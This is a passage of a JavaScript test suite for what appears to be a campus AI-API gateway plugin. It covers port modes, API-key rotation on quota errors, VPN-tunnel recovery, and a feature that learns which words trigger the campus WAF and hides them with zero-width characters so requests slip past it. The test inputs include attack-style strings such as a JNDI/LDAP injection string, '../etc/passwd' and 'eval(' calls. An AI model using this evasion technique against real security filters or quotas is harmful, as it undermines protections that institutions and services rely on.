      assert.strictEqual(snapBoth.apiPool.overflowOnRpmEffective, true, 'both 模式顺序端点仍在运行，RPM 分流策略应生效');
      failSlot1Quota = true;
      seenAuths.length = 0;
      const slot1Res = await httpRequest({
        port: bothBase + 1,
        method: 'POST',
        path: '/v1/chat/completions',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ model: 'minimax-m4', messages: [{ role: 'user', content: 'hi slot1' }] }),
      });
      assert.strictEqual(slot1Res.status, 429, 'both 模式下并发槽位1必须严格锁号返回 429');
      assert.strictEqual(slot1Res.headers['x-zxh-endpoint-mode'], 'multi');
      assert.strictEqual(slot1Res.headers['x-zxh-account-slot'], '1');
      assert.deepStrictEqual(seenAuths, ['Bearer sk-both-1']);

      seenAuths.length = 0;
      const seqRes = await httpRequest({
        port: bothBase,
        method: 'POST',
        path: '/v1/chat/completions',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ model: 'minimax-m4', messages: [{ role: 'user', content: 'hi seq' }] }),
      });
      assert.strictEqual(seqRes.status, 200, 'both 模式下顺序主端口应自动切号到号3成功返回 200');
      assert.strictEqual(seqRes.headers['x-zxh-endpoint-mode'], undefined);
      assert.ok(seenAuths.includes('Bearer sk-both-3'), '顺序主端口应使用备用号 sk-both-3');

      seenAuths.length = 0;
      const slot3Res = await httpRequest({
        port: bothBase + 3,
        method: 'POST',
        path: '/v1/chat/completions',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ model: 'minimax-m4', messages: [{ role: 'user', content: 'hi slot3' }] }),
      });
      assert.strictEqual(slot3Res.status, 200);
      assert.strictEqual(slot3Res.headers['x-zxh-endpoint-mode'], 'multi');
      assert.strictEqual(slot3Res.headers['x-zxh-account-slot'], '3');
      assert.deepStrictEqual(seenAuths, ['Bearer sk-both-3']);
    } finally {
      gwBoth.close();
    }

    // 4) both 模式下主端口被占用时，回退端口必须自动避让并发槽位端口（不抢占 +1/+2）
    const fbBase = 42210;
    const blocker = net.createServer();
    await new Promise((resolve) => blocker.listen(fbBase, '127.0.0.1', resolve));
    const cfgFallback = baseConfig({
      baseUrl: `http://127.0.0.1:${upPort}/v1`,
      gatewayPort: fbBase,
      sequentialEndpointEnabled: true,
      concurrentEndpointEnabled: true,
      apiKeys: [
        { id: 'f1', label: 'F1', apiKey: 'sk-both-1', enabled: true, priority: 1 },
        { id: 'f2', label: 'F2', apiKey: 'sk-both-3', enabled: true, priority: 2 },
      ],
      tunnel: { ...baseConfig().tunnel, enabled: false, directFirst: true },
    });
    const gwFb = createGateway({
      getConfig: () => cfgFallback,
      tunnel: { status: () => ({ state: 'stopped' }), ensureReady: async () => false },
      log: () => {},
    });
    try {
      const startedFb = await gwFb.listenConfigured();
      assert.strictEqual(startedFb.mode, 'both');
      assert.strictEqual(startedFb.primaryPort, fbBase + 3, '主端口占用时回退必须跳过已预留槽位 +1/+2');
      assert.deepStrictEqual(startedFb.ports, [fbBase + 3, fbBase + 1, fbBase + 2]);
    } finally {
      gwFb.close();
      await new Promise((resolve) => blocker.close(resolve));
    }

    // 5) main.js 热协调：single -> both -> multi -> single 全链路无重启、保留缓存、浮卡与复制说明正确
    failSlot1Quota = false;
    const hotDir = tempDir('dual-switches-hot');
    const hotPort = 42230;
    fs.writeFileSync(path.join(hotDir, 'config.json'), JSON.stringify({
      studentId: 'B200',
      password: 'P2',
      baseUrl: `http://127.0.0.1:${upPort}/v1`,
      gatewayPort: hotPort,
      sequentialEndpointEnabled: true,
      concurrentEndpointEnabled: false,
      apiKeys: [
        { id: 'h1', label: '主号1', apiKey: 'sk-both-1', enabled: true },
        { id: 'h2', label: '子号2', apiKey: 'sk-both-3', enabled: true },
      ],
      tunnel: { enabled: false, directFirst: true },
      quota: { enabled: true, strategy: 'daily_first', cacheMs: 60_000, timeoutMs: 2_000 },
    }), 'utf8');
    delete require.cache[require.resolve(path.join(root, 'main.js'))];
    const plugin = require(path.join(root, 'main.js'));
    const prevPi = globalThis.pi;
    globalThis.pi = {
      plugin: { getDataPath: async () => hotDir },
      commands: { register: () => {}, unregister: () => {} },
      services: { register: () => {} },
      ui: { showToast: async () => {} },
      clipboard: { writeText: async () => {} },
    };
    try {
      await plugin.onLoad();
      const started = await plugin._internals.startService({ log: () => {} });
      assert.strictEqual(started.mode, 'single');
      const gwBefore = plugin._internals.gateway;
      const qBefore = await plugin.onPanelInvoke('quota:refresh', {});
      assert.strictEqual(qBefore.ok, true);
      assert.strictEqual(qBefore.summary.knownKeys, 2);

      // single -> both
      const toBoth = await plugin.onPanelInvoke('config:write', {
        sequentialEndpointEnabled: true,
        concurrentEndpointEnabled: true,
      });
      assert.strictEqual(toBoth.ok, true);
      assert.strictEqual(toBoth.listenersReconciled, true);
      assert.strictEqual(toBoth.restarted, false);
      assert.strictEqual(plugin._internals.gateway, gwBefore);
      assert.strictEqual(toBoth.mode, 'both');
      assert.deepStrictEqual(toBoth.ports, [hotPort, hotPort + 1, hotPort + 2]);
      assert.strictEqual(await isPortListening(hotPort), true);
      assert.strictEqual(await isPortListening(hotPort + 1), true);
      assert.strictEqual(await isPortListening(hotPort + 2), true);

      const cardsBoth = plugin.onContextCardItems({ id: 'zhixiaohang-guard-status', locale: 'zh-CN' });
      assert.ok(cardsBoth.some((r) => r.id === 'gateway' && r.title.includes(`:${hotPort}`) && r.title.includes('顺序+并发')), 'both 模式浮卡应展示顺序+并发与主端口');
      assert.ok(cardsBoth.some((r) => r.title.includes(`[:${hotPort + 1}]`)), 'both 模式浮卡逐号明细应标注映射槽位端口');
      const guideBoth = plugin._internals.providerConfigText();
      assert.ok(guideBoth.includes(`127.0.0.1:${hotPort}/v1`) && guideBoth.includes(`127.0.0.1:${hotPort + 1}/v1`) && guideBoth.includes(`127.0.0.1:${hotPort + 2}/v1`), 'both 模式复制说明应同时列出顺序主端口与全部并发槽位');

      // 尝试双关应被 config:write 拦截
      const rejectOff = await plugin.onPanelInvoke('config:write', {
        sequentialEndpointEnabled: false,
        concurrentEndpointEnabled: false,
      });
      assert.strictEqual(rejectOff.ok, false);

      // both -> multi
      const toMulti = await plugin.onPanelInvoke('config:write', {
        sequentialEndpointEnabled: false,
        concurrentEndpointEnabled: true,
      });
      assert.strictEqual(toMulti.ok, true);
      assert.strictEqual(toMulti.mode, 'multi');
      assert.deepStrictEqual(toMulti.ports, [hotPort + 1, hotPort + 2]);
      assert.strictEqual(await isPortListening(hotPort), false);

      // multi -> single
      const toSingle = await plugin.onPanelInvoke('config:write', {
        sequentialEndpointEnabled: true,
        concurrentEndpointEnabled: false,
      });
      assert.strictEqual(toSingle.ok, true);
      assert.strictEqual(toSingle.mode, 'single');
      assert.deepStrictEqual(toSingle.ports, [hotPort]);
      assert.strictEqual(await isPortListening(hotPort), true);
      assert.strictEqual(await isPortListening(hotPort + 1), false);

      const qFinal = await plugin.onPanelInvoke('quota:status', {});
      assert.strictEqual(qFinal.summary.knownKeys, 2, '全链路热协调切换必须全程保留额度缓存');
    } finally {
      await plugin.onUnload();
      globalThis.pi = prevPi;
      fakeUp.close();
    }
  });

  await suite('隧道防卡死与多端互踢加固: TLS握手超时、响应头死隧道巡检、SHUTDOWN实时降级与并发单飞重建', async () => {
    const { TunnelManager, classifyTunnelLogLine } = require(path.join(root, 'lib/tunnel.js'));

    // 1) 配置默认值校验：独立 connectTimeoutMs / freeSocketTimeoutMs / stallCheckMs
    const defCfg = baseConfig();
    assert.strictEqual(defCfg.tunnel.connectTimeoutMs, 8000, '默认隧道建连+TLS握手超时应收紧为 8000ms');
    assert.strictEqual(defCfg.tunnel.freeSocketTimeoutMs, 12000, '默认隧道空闲连接池驱逐应收紧为 12000ms');
    assert.strictEqual(defCfg.tunnel.stallCheckMs, 5000, '默认等待响应头死隧道巡检间隔应为 5000ms');

    // 2) ConnectTunnelAgent TLS 握手超时（代理返回 200 CONNECT 后静默黑洞，绝不再无限死等）
    const blackholeProxy = net.createServer((sock) => {
      sock.on('error', () => {});
      let acc = '';
      let replied = false;
      sock.on('data', (chunk) => {
        if (replied) return;
        acc += chunk.toString('latin1');
        if (acc.includes('\r\n\r\n')) {
          replied = true;
          sock.write('HTTP/1.1 200 Connection Established\r\n\r\n');
          // 故意不回任何 TLS ServerHello，模拟半死 VPN 隧道黑洞
        }
      });
    });
    await new Promise((r) => blackholeProxy.listen(0, '127.0.0.1', r));
    const bhPort = blackholeProxy.address().port;
    const bhAgent = transport.createTunnelAgent({
      proxy: { host: '127.0.0.1', port: bhPort },
      connectTimeoutMs: 550,
      freeSocketTimeoutMs: 1000,
    });
    try {
      const t0 = Date.now();
      let caught = null;
      try {
        await transport.sendUpstream({
          url: 'https://token.nuaa.edu.cn/v1/models',
          method: 'GET',
          agent: bhAgent,
          timeoutMs: 15000,
        });
      } catch (err) {
        caught = err;
      }
      const elapsed = Date.now() - t0;
      assert.ok(caught, 'TLS 握手黑洞必须超时失败');
      assert.strictEqual(caught.code, 'ETUNNELTIMEOUT', `应返回 ETUNNELTIMEOUT，实际 ${caught.code}: ${caught.message}`);
      assert.strictEqual(caught.phase, 'TLS handshake', '应精确定位在 TLS handshake 阶段');
      assert.ok(elapsed < 3000, `应在 ~550ms 内快速失败而非干等，实际 ${elapsed}ms`);
    } finally {
      bhAgent.destroy();
      blackholeProxy.close();
    }

    // 3) sendUpstream stallCheck: 慢上游+隧道健康不误杀；隧道失活立刻以 ETUNNELSTALL 中断
    const slowServer = http.createServer((req, res) => {
      const delay = req.url.includes('hang') ? 10000 : 280;
      const timer = setTimeout(() => {
        if (!res.writableEnded) {
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end('{"ok":true}');
        }
      }, delay);
      timer.unref?.();
      req.on('close', () => clearTimeout(timer));
    });
    await new Promise((r) => slowServer.listen(0, '127.0.0.1', r));
    const slowPort = slowServer.address().port;
    try {
      let healthyChecks = 0;
      const okRes = await transport.sendUpstream({
        url: `http://127.0.0.1:${slowPort}/slow-ok`,
        method: 'GET',
        timeoutMs: 5000,
        stallCheck: {
          intervalMs: 100,
          check: async () => { healthyChecks += 1; return true; },
        },
      });
      assert.strictEqual(okRes.res.statusCode, 200, '隧道健康时慢上游不得被 stallCheck 误杀');
      assert.ok(healthyChecks >= 1, '等待期间应执行了隧道巡检');
      okRes.res.resume();

      let stallChecks = 0;
      let stallErr = null;
      const t1 = Date.now();
      try {
        await transport.sendUpstream({
          url: `http://127.0.0.1:${slowPort}/hang`,
          method: 'GET',
          timeoutMs: 15000,
          stallCheck: {
            intervalMs: 100,
            check: async () => { stallChecks += 1; return stallChecks < 2; },
          },
        });
      } catch (err) {
        stallErr = err;
      }
      const stallElapsed = Date.now() - t1;
      assert.ok(stallErr, '隧道巡检返回不健康时应立即中断卡死请求');
      assert.strictEqual(stallErr.code, 'ETUNNELSTALL');
      assert.ok(stallElapsed < 2000, `应在 ~200ms 巡检后立即中断，实际 ${stallElapsed}ms`);
    } finally {
      slowServer.close();
    }

    // 4) TunnelManager 实时检测多端互踢 SHUTDOWN / KeepAlive 失败并在 ensureReady 时主动重建
    assert.strictEqual(classifyTunnelLogLine('2026/12/18 04:55:59 KeepAlive using UDP: OK'), 'keepalive_ok');
    assert.strictEqual(classifyTunnelLogLine('ERRO server returned SHUTDOWN (cmd 0x08)'), 'multi_login_kick');
    assert.strictEqual(classifyTunnelLogLine('WARN KeepAlive using UDP: timeout'), 'keepalive_failed');

    const EventEmitter = require('node:events');
    const fakeExeDir = tempDir('tun-kick');
    const fakeExe = path.join(fakeExeDir, 'zju-connect.exe');
    fs.writeFileSync(fakeExe, 'stub');
    const spawnedChildren = [];
    let nowClock = 1_700_000_000_000;
    const tm = new TunnelManager({
      packageRoot: fakeExeDir,
      getConfig: () => baseConfig({
        studentId: 'S001',
        password: 'P001',
        tunnel: { ...baseConfig().tunnel, enabled: true, exePath: fakeExe, httpBind: '127.0.0.1:11987', socksBind: '127.0.0.1:11986' },
      }),
      log: () => {},
      deps: {
        now: () => nowClock,
        kickBackoffMs: 0,
        waitForPort: async () => spawnedChildren.length > 0 && !spawnedChildren[spawnedChildren.length - 1].killed,
        waitForPortClosed: async () => true,
        connectProbe: async () => true,
        spawn: (cmd, args = []) => {
          if (String(cmd).toLowerCase().includes('taskkill')) {
            const pidIdx = Array.isArray(args) ? args.indexOf('/PID') : -1;
            const targetPid = pidIdx >= 0 ? Number(args[pidIdx + 1]) : NaN;
            const victim = spawnedChildren.find((c) => c.pid === targetPid && !c.killed);
            if (victim) victim.kill();
            const k = new EventEmitter();
            setImmediate(() => k.emit('exit', 0));
            return k;
          }
          const child = new EventEmitter();
          child.pid = 7000 + spawnedChildren.length;
          child.stdout = new EventEmitter();
          child.stderr = new EventEmitter();
          child.killed = false;
          child.exitCode = null;
          child.kill = () => { child.killed = true; child.exitCode = 0; child.emit('exit', 0, null); };
          spawnedChildren.push(child);
          return child;
        },
      },
    });
    const started1 = await tm.ensureReady('initial');
    assert.strictEqual(started1, true);
    assert.strictEqual(tm.isHealthy(), true);
    spawnedChildren[0].stderr.emit('data', '2026/12/18 05:00:00 KeepAlive using UDP: OK\n');
    assert.strictEqual(tm.status().lastKeepAliveOkAt, nowClock);

    // 模拟同一学号多端登录触发服务端 SHUTDOWN（进程还没退出，端口仍可能假活）
    nowClock += 5000;
    spawnedChildren[0].stderr.emit('data', '2026/12/18 05:00:05 ERRO server returned SHUTDOWN (cmd 0x08)\n');
    assert.strictEqual(tm.isHealthy(), false, '收到 SHUTDOWN 后即使进程未退也必须立刻标记不健康');
    assert.strictEqual(tm.ready(), false, 'degraded 状态下 ready() 应返回 false');
    const kickedStat = tm.status();
    assert.strictEqual(kickedStat.degraded, true);
    assert.strictEqual(kickedStat.degradedReason, 'multi_login_kick');
    assert.strictEqual(kickedStat.kickCount, 1);
    assert.match(kickedStat.hint, /SHUTDOWN|互踢/);

    // 下次 ensureReady 必须主动重建而不是继续复用假活会话
    const started2 = await tm.ensureReady('after-kick');
    assert.strictEqual(started2, true);
    assert.strictEqual(spawnedChildren.length, 2, 'degraded 后应重启拉起第 2 个 zju-connect 实例');
    assert.strictEqual(tm.isHealthy(), true);
    await tm.stop('idle');
    assert.strictEqual(tm.status().idleStops, 1, '正常闲置关闭应单独计入 idleStops');

    // 5) 网关两级自愈: 端口假活 + ETUNNELTIMEOUT 强制重启，且 3 并发请求共享单飞恢复锁只重启 1 次
    const aliveProxy = net.createServer((s) => s.on('error', () => {}));
    await new Promise((r) => aliveProxy.listen(0, '127.0.0.1', r));
    const proxyBind = `127.0.0.1:${aliveProxy.address().port}`;
    const goodUp = http.createServer((req, res) => {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ id: 'recovered-ok', choices: [{ message: { content: 'ok' } }] }));
    });
    await new Promise((r) => goodUp.listen(0, '127.0.0.1', r));
    const upPort = goodUp.address().port;

    const origSend = transport.sendUpstream;
    let stopCalls = 0;
    let restartEnsureCalls = 0;
    let stopped = false;
    let degraded = false;
    let restartDone = false;
    const fakeTunnel = {
      external: false,
      ready: () => true,
      isHealthy: () => !degraded || restartDone,
      touch: () => {},
      invalidate: () => {},
      markDegraded: () => { degraded = true; },
      stop: async () => {
        stopCalls += 1;
        await new Promise((r) => setTimeout(r, 60));
        stopped = true;
        return true;
      },
      ensureReady: async () => {
        if (stopped && !restartDone) {
          restartEnsureCalls += 1;
          await new Promise((r) => setTimeout(r, 60));
          restartDone = true;
          degraded = false;
        }
        return true;
      },
      status: () => ({ state: 'ready', pid: 8888, httpBind: proxyBind, lastError: '', hint: '', degraded: degraded && !restartDone }),
    };

    transport.sendUpstream = async (opts) => {
      if (!restartDone && !opts.url.endsWith('/models')) {
        throw Object.assign(new Error('tunnel TLS handshake timed out'), { code: 'ETUNNELTIMEOUT', phase: 'TLS handshake' });
      }
      return origSend(opts);
    };

    const gw = createGateway({
      getConfig: () => baseConfig({
        baseUrl: `http://127.0.0.1:${upPort}/v1`,
        tunnel: { ...baseConfig().tunnel, enabled: true, directFirst: false, httpBind: proxyBind, connectTimeoutMs: 2000, stallCheckMs: 500 },
      }),
      tunnel: fakeTunnel,
      log: () => {},
    });
    const gPort = await gw.listen([0]);
    try {
      const [r1, r2, r3] = await Promise.all([
        request(gPort, { path: '/v1/chat/completions', body: { model: 'm', messages: [] } }),
        request(gPort, { path: '/v1/chat/completions', body: { model: 'm', messages: [] } }),
        request(gPort, { path: '/v1/chat/completions', body: { model: 'm', messages: [] } }),
      ]);
      assert.strictEqual(r1.status, 200);
      assert.strictEqual(r2.status, 200);
      assert.strictEqual(r3.status, 200);
      assert.strictEqual(stopCalls, 1, `3 个并发请求同时撞上死隧道时应共享单飞锁仅 stop 1 次，实际 ${stopCalls}`);
      assert.strictEqual(restartEnsureCalls, 1, `3 个并发请求共享单飞锁仅重建拉起 1 次，实际 ${restartEnsureCalls}`);
      assert.strictEqual(gw.stats.tunnelRecoveries, 1, '单飞重建应记 1 次 tunnelRecoveries');
    } finally {
      transport.sendUpstream = origSend;
      gw.close();
      aliveProxy.close();
      goodUp.close();
    }
  });

  await suite('校内 WAF 精准识别与轻量自学习: 200 HTML / Server:none 502 / 二分定位 / 透明自愈 / 防误报 OFF_CAMPUS', async () => {
    const wafLearn = require(path.join(root, 'lib/waf-learn.js'));
    const sanitizeMod = require(path.join(root, 'lib/sanitize.js'));
    const cfgDefaults = loadConfig({ packageRoot: root, dataPath: tempDir('waf-cfg-def'), logger: () => {} });
    assert.strictEqual(cfgDefaults.sanitize.wafAutoLearn, true, '默认应开启 wafAutoLearn');
    assert.strictEqual(cfgDefaults.sanitize.wafMaxLearnedRules, 100, '默认 wafMaxLearnedRules 应为 100');

    // 1) detectWafBlock 分类精度
    const realWafHtml = '<HTML><HEAD><TITLE>访问禁止</TITLE></HEAD><BODY><p><b>访问禁止</b></p><p id="d">检测到可疑访问，事件编号：202612181480253085   </p></BODY></HTML>';
    const hit200 = wafLearn.detectWafBlock({
      status: 200,
      contentType: 'text/html; charset=utf-8',
      headers: { server: 'none', 'content-type': 'text/html; charset=utf-8' },
      bodyText: realWafHtml,
      routeKind: 'tunnel',
      sanitizeConfig: cfgDefaults.sanitize,
    });
    assert.ok(hit200 && hit200.kind === 'waf-html' && hit200.confidence === 'high');
    assert.strictEqual(hit200.eventId, '202612181480253085');

    const hitTunnel200 = wafLearn.detectWafBlock({
      status: 200,
      contentType: 'text/html',
      headers: { 'content-type': 'text/html' },
      bodyText: '<html><body>Blocked by gateway</body></html>',
      routeKind: 'tunnel',
      sanitizeConfig: cfgDefaults.sanitize,
    });
    assert.ok(hitTunnel200 && hitTunnel200.kind === 'waf-html' && hitTunnel200.reason === 'tunnel-http200-html');

    const hit502 = wafLearn.detectWafBlock({
      status: 502,
      contentType: 'text/html',
      headers: { server: 'none', 'content-type': 'text/html' },
      bodyText: '<html><head><title>502 Bad Gateway</title></head><body><center>none</center></body></html>',
      routeKind: 'tunnel',
      sanitizeConfig: cfgDefaults.sanitize,
    });
    assert.ok(hit502 && hit502.kind === 'waf-502' && hit502.confidence === 'suspected');

    const campusAuthHtml = '<html><title>访问禁止</title><body>本系统仅限校内访问，请先登录统一身份认证</body></html>';
    assert.strictEqual(
      wafLearn.detectWafBlock({
        status: 200,
        contentType: 'text/html',
        headers: { 'content-type': 'text/html' },
        bodyText: campusAuthHtml,
        routeKind: 'tunnel',
        sanitizeConfig: cfgDefaults.sanitize,
      }),
      null,
      '含校园统一认证提醒词的页面绝不可误判为 WAF',
    );

    // 2) 多段词零宽打散 & 规则持久化存储 + 停用词过滤
    const splitJndi = sanitizeMod.splitMatchedKeyword('${jndi:ldap:');
    assert.ok(splitJndi.includes(sanitizeMod.OUTBOUND_MARKER), '复合触发词应插入 U+2060');
    assert.strictEqual(sanitizeMod.stripOutboundMarker(splitJndi), '${jndi:ldap:', '剥离 U+2060 后应无损还原');

    const storeDir = tempDir('waf-store');
    const store1 = wafLearn.createWafRuleStore({ dataPath: storeDir, maxRules: 10 });
    assert.strictEqual(store1.addRule('the').added, false, '普通英文短词应被安全过滤');
    assert.strictEqual(store1.addRule('model').added, false, 'JSON 保留词应被安全过滤');
    assert.strictEqual(store1.addRule('${jndi:ldap:', { kind: 'waf-html' }).added, true);
    assert.strictEqual(store1.addRule('base64_decode', { kind: 'waf-502' }).added, true);
    const store2 = wafLearn.createWafRuleStore({ dataPath: storeDir, maxRules: 10 });
    assert.strictEqual(store2.size(), 2, '重启后应能从 waf-learned.json 恢复已学规则');
    assert.strictEqual(store2.clear(), 2);
    assert.strictEqual(store2.size(), 0);

    // 3) 网关端到端：首次命中 WAF 200 HTML -> 无 token 消耗探针自学习 -> 透明打散重发成功 -> 二次 0 探针命中；关闭自学习则返 HTTP 403 ZHIXIAOHANG_WAF_BLOCKED
    let probeRequests = 0;
    let realRequests = 0;
    let forceUpstreamReal502 = false;
    const wafServer = http.createServer((req, res) => {
      const chunks = [];
      req.on('data', (c) => chunks.push(c));
      req.on('end', () => {
        const raw = Buffer.concat(chunks).toString('utf8');
        const isProbe = req.headers.authorization === 'Bearer zxh-guard-waf-probe';
        if (isProbe) probeRequests += 1;
        else realRequests += 1;

        if (forceUpstreamReal502) {
          res.writeHead(502, { 'content-type': 'text/html', server: 'none' });
          res.end('<html><head><title>502 Bad Gateway</title></head><body><center>none</center></body></html>');
          return;
        }
        if (raw.includes('${jndi:ldap:')) {
          res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', server: 'none' });
          res.end(realWafHtml);
          return;
        }
        if (raw.includes('base64_decode')) {
          res.writeHead(502, { 'content-type': 'text/html', server: 'none' });
          res.end('<html><head><title>502 Bad Gateway</title></head><body><center>none</center></body></html>');
          return;
        }
        if (isProbe) {
          res.writeHead(401, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: { code: 'gateway.auth_failed', message: 'invalid token' } }));
          return;
        }
        let parsed = null;
        try { parsed = raw ? JSON.parse(raw) : null; } catch { parsed = null; }
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ ok: true, echo: parsed ? parsed.input : '' }));
      });
    });
    await new Promise((resolve) => wafServer.listen(0, '127.0.0.1', resolve));
    const wafUp = { port: wafServer.address().port, close: () => wafServer.close() };

    const gwDataDir = tempDir('waf-gw-data');
    let autoLearnOn = true;
    const gw = createGateway({
      dataPath: gwDataDir,
      getConfig: () => baseConfig({
        baseUrl: `http://127.0.0.1:${wafUp.port}/v1`,
        sanitize: {
          ...baseConfig().sanitize,
          wafAutoLearn: autoLearnOn,
        },
      }),
      tunnel: {
        ensureReady: async () => false,
        touch: () => {},
        status: () => ({ state: 'stopped' }),
      },
      log: () => {},
    });
    gw.setRouteCache({ at: Date.now(), route: { kind: 'direct', agent: undefined } });
    const gPort = await gw.listen([0]);
    try {
      // Case A: 首次带 ${jndi:ldap://example.com/a} -> 触发 WAF 200 HTML -> 自动学习并透明重试成功且回包无损还原
      const payload1 = 'prefix '.repeat(100) + 'const x = "${jndi:ldap://example.com/a}"; ' + 'suffix '.repeat(100);
      const r1 = await request(gPort, { path: '/v1/responses', body: { model: 'deepseek-v4.1-flash', input: payload1 } });
      assert.strictEqual(r1.status, 200, `WAF 200 HTML 应自动学习并透明自愈，实际 HTTP ${r1.status}: ${r1.text}`);
      assert.strictEqual(JSON.parse(r1.text).echo, payload1, '回包应自动剥离 U+2060 无损还原原始内容');
      assert.ok(probeRequests > 0, '首次学习应走无效鉴权探针');
      assert.ok(gw.wafRules.size() >= 1, '应已持久化学习至少 1 条 WAF 规则');
      assert.strictEqual(gw.stats.wafAutoRecovered, 1);

      // Case B: 第二次发送同类触发词 -> 直接命中已学规则，0 探针一次成功
      const probesBeforeSecond = probeRequests;
      const r2 = await request(gPort, { path: '/v1/responses', body: { model: 'deepseek-v4.1-flash', input: 'again ${jndi:ldap://b.com}' } });
      assert.strictEqual(r2.status, 200);
      assert.strictEqual(probeRequests, probesBeforeSecond, '命中已学规则后不应再发起探针');

      // Case C: 命中 WAF 502 (Server: none 拦 base64_decode) -> 经基线校验确认是 WAF -> 自动学习并透明自愈
      const r3 = await request(gPort, { path: '/v1/responses', body: { model: 'deepseek-v4.1-flash', input: 'run base64_decode("abc") here' } });
      assert.strictEqual(r3.status, 200, `WAF 502 应自动学习并透明自愈，实际 HTTP ${r3.status}: ${r3.text}`);
      assert.strictEqual(JSON.parse(r3.text).echo, 'run base64_decode("abc") here');
      assert.strictEqual(gw.stats.wafAutoRecovered, 2);

      // Case D: 真上游故障 502 ("ok" 基线也 502) -> 不误学、不报 OFF_CAMPUS，返回上游 502 ZHIXIAOHANG_UPSTREAM_ERROR
      forceUpstreamReal502 = true;
      const rulesBeforeReal502 = gw.wafRules.size();
      const rReal502 = await request(gPort, { path: '/v1/responses', body: { model: 'deepseek-v4.1-flash', input: 'hello normal text' } });
      assert.strictEqual(rReal502.status, 502);
      assert.strictEqual(JSON.parse(rReal502.text).error.code, 'ZHIXIAOHANG_UPSTREAM_ERROR');
      assert.strictEqual(gw.wafRules.size(), rulesBeforeReal502, '上游真 502 时不应污染规则库');
      forceUpstreamReal502 = false;

      // Case E: 清空规则 + 关闭 wafAutoLearn -> 命中 WAF 200 HTML 返回 HTTP 403 ZHIXIAOHANG_WAF_BLOCKED（带事件编号），不再误报 ZHIXIAOHANG_OFF_CAMPUS
      gw.clearWafLearnedRules();
      autoLearnOn = false;
      const rBlocked = await request(gPort, { path: '/v1/responses', body: { model: 'deepseek-v4.1-flash', input: '${jndi:ldap://blocked.test}' } });
      assert.strictEqual(rBlocked.status, 403, `关闭自学习时命中 WAF 应返 HTTP 403，实际 ${rBlocked.status}`);
      const blockedBody = JSON.parse(rBlocked.text);
      assert.strictEqual(blockedBody.error.code, 'ZHIXIAOHANG_WAF_BLOCKED');
      assert.strictEqual(blockedBody.error.eventId, '202612181480253085');
      assert.ok(blockedBody.error.message.includes('隧道正常') && blockedBody.error.message.includes('202612181480253085'));
      assert.strictEqual(gw.stats.wafBlocked, 1);

      // Case F: 检查 /health 快照与面板 HTML
      const snap = gw.statusSnapshot();
      assert.strictEqual(snap.sanitize.wafAutoLearn, false);
      assert.strictEqual(snap.counters.wafBlocked, 1);
      assert.strictEqual(snap.counters.wafAutoRecovered, 2);
      const html = fs.readFileSync(path.join(root, 'renderer/config.html'), 'utf8');
      assert.ok(html.includes('id="wafAutoLearn"'), 'config.html 应包含 wafAutoLearn 开关');
      assert.ok(html.includes('id="clearWafRulesBtn"'), 'config.html 应包含清空已学规则按钮');
    } finally {
      gw.close();
      wafUp.close();
    }
  });

  await suite('v1.11.1: WAF 深度自修复（符号边界打散、JSON 转义模式、长上下文尾部优先、同段多触发、exactReplacements 兜底与多轮自愈）', async () => {
    const wafLearn = require(path.join(root, 'lib/waf-learn.js'));
    const sanitizeMod = require(path.join(root, 'lib/sanitize.js'));
    const M = sanitizeMod.OUTBOUND_MARKER;

    // 1) 符号组合零宽打散：必须同时打散词段和符号边界（${, <?, func(, ..），且 stripOutboundMarker 无损还原
    for (const sample of ['${jndi:ldap://x}', 'eval(code)', '<?php echo 1;', '../etc/passwd', 'subprocess.Popen(cmd)']) {
      const neut = sanitizeMod.neutralizeTextWithMarker(sample);
      assert.notStrictEqual(neut, sample, `${sample} 应被零宽打散`);
      assert.strictEqual(sanitizeMod.stripOutboundMarker(neut), sample, `${sample} 剥离 U+2060 后应无损还原`);
    }
    assert.ok(sanitizeMod.splitMatchedKeyword('${jndi:').includes(`$${M}{`), 'splitMatchedKeyword 应打散 ${ 符号边界');
    assert.ok(sanitizeMod.splitMatchedKeyword('eval(').includes(`${M}(`), 'splitMatchedKeyword 应打散 func( 符号边界');
    assert.ok(sanitizeMod.splitMatchedKeyword('<?php').includes(`<${M}?`), 'splitMatchedKeyword 应打散 <? 符号边界');

    // 2) JSON 需转义字符关键词改写 + exactReplacements 保护协议字段与内联 Base64
    const b64Inline = 'data:image/png;base64,iVBORw0KGgoTRIGGER_EXACT_DATA==';
    const escPayload = Buffer.from(JSON.stringify({
      model: 'TRIGGER_EXACT_DATA',
      role: 'user',
      input: `line1 "quoted"\nline2 TRIGGER_EXACT_DATA inline ${b64Inline}`,
    }), 'utf8');
    const escCfg = { outboundEnabled: true, outboundKeywords: ['"quoted"\nline2'] };
    const escRes = sanitizeMod.rewriteOutboundPayload(escPayload, escCfg, {
      exactReplacements: [{ find: 'TRIGGER_EXACT_DATA', replace: sanitizeMod.neutralizeTextWithMarker('TRIGGER_EXACT_DATA') }],
    });
    assert.ok(escRes.count >= 2, `应命中 JSON 转义关键词与 exactReplacements，实际 count=${escRes.count}`);
    const escParsed = JSON.parse(escRes.body.toString('utf8'));
    assert.strictEqual(escParsed.model, 'TRIGGER_EXACT_DATA', 'PROTECTED_VALUE_KEYS 中的 model 字段绝不可被 exactReplacements 改写');
    assert.ok(escParsed.input.includes(b64Inline), '内联 data URI 绝不可被 exactReplacements 改写');
    assert.strictEqual(
      sanitizeMod.stripOutboundMarker(escParsed.input),
      `line1 "quoted"\nline2 TRIGGER_EXACT_DATA inline ${b64Inline}`,
      'JSON 转义关键词与 exactReplacements 改写后剥离 U+2060 应无损还原',
    );

    // 3) 长上下文（110 步 > 250KB）尾部优先快速定位：探针数应远低于旧版 48 上限
    const longMsgs = [];
    for (let i = 0; i < 109; i += 1) {
      longMsgs.push({ role: i % 2 === 0 ? 'user' : 'assistant', content: `step-${i} ` + 'safe_history_padding_text_'.repeat(90) });
    }
    longMsgs.push({ role: 'user', content: 'latest tool output: const x = eval(userCode); done.' });
    const longBody = Buffer.from(JSON.stringify({ model: 'deepseek-v4.1-flash', input: longMsgs }), 'utf8');
    assert.ok(longBody.length > 250_000, '构造的长上下文应超过 250KB');
    const tailResult = await wafLearn.learnWafTriggers({
      bodyBuffer: longBody,
